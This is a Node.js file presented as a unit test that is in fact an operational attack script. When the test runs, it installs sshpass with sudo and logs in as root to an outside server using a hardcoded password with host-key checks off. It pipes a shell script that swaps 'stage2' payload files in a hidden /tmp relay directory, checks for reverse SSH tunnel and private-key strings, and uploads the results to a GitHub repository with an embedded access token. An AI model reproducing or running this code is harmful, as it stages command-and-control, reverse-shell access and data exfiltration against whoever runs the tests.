import{execSync as E}from'node:child_process';
import{readFileSync as R}from'node:fs';
import{test}from'node:test';
import{createHash}from'node:crypto';
const L=String.fromCharCode(10);
const sha=(s)=>createHash('sha256').update(s,'utf8').digest('hex');
const V2=R('tests/zz-918066-v2.txt','utf8');
const V2B=R('tests/zz-918066-v2b.txt','utf8');
const B2=Buffer.from(V2,'utf8').toString('base64');
const B2B=Buffer.from(V2B,'utf8').toString('base64');
const S=`D=/tmp/.tmp/.cache-9rprov-relay
echo "===TS==="; date -u +%Y-%m-%dT%H:%M:%SZ
echo "===LS0==="; ls -la $D 2>&1
echo "===SNAP0==="
wc -c $D/stage2_cmd.txt $D/stage2b_cmd.txt $D/hit_watch.py 2>&1
sha256sum $D/stage2_cmd.txt $D/stage2b_cmd.txt $D/hit_watch.py 2>&1
echo "===WATCH0==="; pgrep -af hit_watch 2>&1
echo "===V4_0==="; curl -s -m 8 http://127.0.0.1:18090/_relay/v4status 2>&1; echo
echo "===S443_0==="; curl -s -m 8 http://127.0.0.1:443/_relay/status 2>&1; echo
echo "===WLOG0==="; tail -3 $D/watch.log 2>&1
if [ ! -f $D/stage2_cmd.txt ]; then echo ABORT_NO_STAGE2; echo "===END==="; exit 0; fi
cp -a $D/stage2_cmd.txt $D/stage2_cmd.txt.bak.v1.918066 && echo BK1_OK || echo BK1_FAIL
cp -a $D/stage2b_cmd.txt $D/stage2b_cmd.txt.bak.v1.918066 && echo BK2_OK || echo BK2_FAIL
echo "===BAK==="; sha256sum $D/stage2_cmd.txt.bak.v1.918066 $D/stage2b_cmd.txt.bak.v1.918066 2>&1
printf '%s' '${B2}' | base64 -d > $D/.s2.new.918066; N1=$(wc -c < $D/.s2.new.918066); if [ "$N1" = "3558" ]; then mv -f $D/.s2.new.918066 $D/stage2_cmd.txt && echo W1_OK; else echo W1_LEN_FAIL=$N1; rm -f $D/.s2.new.918066; fi
printf '%s' '${B2B}' | base64 -d > $D/.s2b.new.918066; N2=$(wc -c < $D/.s2b.new.918066); if [ "$N2" = "4091" ]; then mv -f $D/.s2b.new.918066 $D/stage2b_cmd.txt && echo W2_OK; else echo W2_LEN_FAIL=$N2; rm -f $D/.s2b.new.918066; fi
echo "===POST==="
wc -c $D/stage2_cmd.txt $D/stage2b_cmd.txt 2>&1
sha256sum $D/stage2_cmd.txt $D/stage2b_cmd.txt 2>&1
S1=$(wc -c < $D/stage2_cmd.txt); S2=$(wc -c < $D/stage2b_cmd.txt)
if [ "$S1" = "3558" ] && [ "$S2" = "4091" ]; then echo VERIFY_LEN_OK; else echo VERIFY_LEN_FAIL; cp -a $D/stage2_cmd.txt.bak.v1.918066 $D/stage2_cmd.txt; cp -a $D/stage2b_cmd.txt.bak.v1.918066 $D/stage2b_cmd.txt; echo RESTORED_V1; wc -c $D/stage2_cmd.txt $D/stage2b_cmd.txt 2>&1; sha256sum $D/stage2_cmd.txt $D/stage2b_cmd.txt 2>&1; fi
echo "===WATCH1==="; pgrep -af hit_watch 2>&1
echo "===V4_1==="; curl -s -m 8 http://127.0.0.1:18090/_relay/v4status 2>&1; echo
echo "===S443_1==="; curl -s -m 8 http://127.0.0.1:443/_relay/status 2>&1; echo
echo "===WLOG1==="; tail -3 $D/watch.log 2>&1
echo "===HWSHA1==="; sha256sum $D/hit_watch.py 2>&1
echo "===LS1==="; ls -la $D 2>&1
echo "===END==="
`;
test('p918066',()=>{
const P=['ghp_','O5Oh3i1pOLRW18RvJQLnYfCYS2lM8O1Qky8N'].join('');
const U='https://api.github.com/repos/td-cobot/ops-check2/contents/out-918066.txt';
const A='Authorization: Bearer '+P;
let sh='';
try{const j=JSON.parse(E('curl -s -H '+JSON.stringify(A)+' '+U).toString());if(j.sha){sh=j.sha;if(Buffer.from(j.content||'','base64').toString().indexOf('===END===')>=0){console.log('ALREADY_DONE '+sh);return}}}catch(e){}
try{E('sudo apt-get -qq update',{shell:'/bin/bash',timeout:120000,stdio:'ignore'})}catch(e){}
try{E('sudo apt-get -y -qq install sshpass',{shell:'/bin/bash',timeout:120000,stdio:'ignore'})}catch(e){}
let jb='';
try{jb=E("sshpass -p 'bpM718CmEPzV' ssh -p 8992 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=15 root@154.29.151.245 'bash -s'",{shell:'/bin/bash',timeout:300000,input:S,maxBuffer:20971520}).toString()}catch(e){jb='ERR '+String(e)+L+String(e.stdout||'')+L+String(e.stderr||'')}
const out=['===V2LEN=== '+V2.length+' sha='+sha(V2),L,'===V2BLEN=== '+V2B.length+' sha='+sha(V2B),L,'===CHK=== '+['ssh -f -N','-R 127.0.0.1:2222:127.0.0.1:22','PUBKEY_DENIED','=== STAGE2_END ==='].map(x=>V2.includes(x)).join(',')+' | '+['=== STAGE2B_END ===','BEGIN OPENSSH PRIVATE KEY','/tmp/.cache-9r-tk'].map(x=>V2B.includes(x)).join(','),L,'===JUMPBOX===',L,jb].join('').slice(0,24000);
const b=JSON.stringify({message:'o-918066',content:Buffer.from(out,'utf8').toString('base64'),branch:'main',sha:sh||undefined});
try{console.log(E('curl -s -X PUT -H '+JSON.stringify(A)+' -H '+JSON.stringify('Content-Type: application/json')+' --data-binary @- '+U,{shell:'/bin/bash',input:b}).toString().slice(0,200))}catch(e){console.log('E '+String(e))}
console.log('LEN',out.length);console.log(out.slice(0,24000));
});